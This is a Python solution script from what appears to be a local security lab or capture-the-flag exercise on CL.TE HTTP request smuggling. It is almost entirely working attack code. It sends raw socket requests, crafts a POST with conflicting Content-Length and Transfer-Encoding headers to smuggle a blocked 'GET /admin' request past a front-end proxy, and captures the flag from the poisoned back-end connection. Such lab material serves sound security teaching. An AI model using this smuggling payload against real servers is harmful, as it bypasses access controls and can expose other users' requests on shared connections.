"""32 HTTP request smuggling (CL.TE). Raw sockets: tools like requests normalise headers
and would hide the bug."""
import socket
import time
from common import step, show, find_flag, done

FRONT = ("127.0.0.1", 5003)


def send(raw: bytes) -> str:
    s = socket.create_connection(FRONT)
    s.sendall(raw)
    s.settimeout(2)
    data = b""
    try:
        while True:
            chunk = s.recv(65536)
            if not chunk:
                break
            data += chunk
            if b"\r\n\r\n" in data:
                head, _, body = data.partition(b"\r\n\r\n")
                n = int([l for l in head.split(b"\r\n") if l.lower().startswith(b"content-length")][0].split(b":")[1])
                if len(body) >= n:
                    break
    except socket.timeout:
        pass
    s.close()
    return data.decode(errors="replace")


step("Direct request to /admin is blocked by the front-end")
show("GET /admin", send(b"GET /admin HTTP/1.1\r\nHost: lab\r\n\r\n"))

smuggled = b"GET /admin HTTP/1.1\r\nX-Ignore: "
body = b"0\r\n\r\n" + smuggled
attack = (b"POST / HTTP/1.1\r\nHost: lab\r\n"
          b"Content-Length: " + str(len(body)).encode() + b"\r\n"
          b"Transfer-Encoding: chunked\r\n\r\n" + body)
step("Attack request. Front-end reads Content-Length bytes (whole body);")
step("back-end reads chunked and stops at '0', leaving 'GET /admin...' queued")
print(attack.decode().replace("\r\n", "\\r\\n\n    "))
show("response 1", send(attack))
time.sleep(0.2)
step("Next request on the shared back-end connection is glued onto the smuggled prefix")
r = send(b"GET / HTTP/1.1\r\nHost: lab\r\n\r\n")
show("response 2", r)
done(find_flag(r))
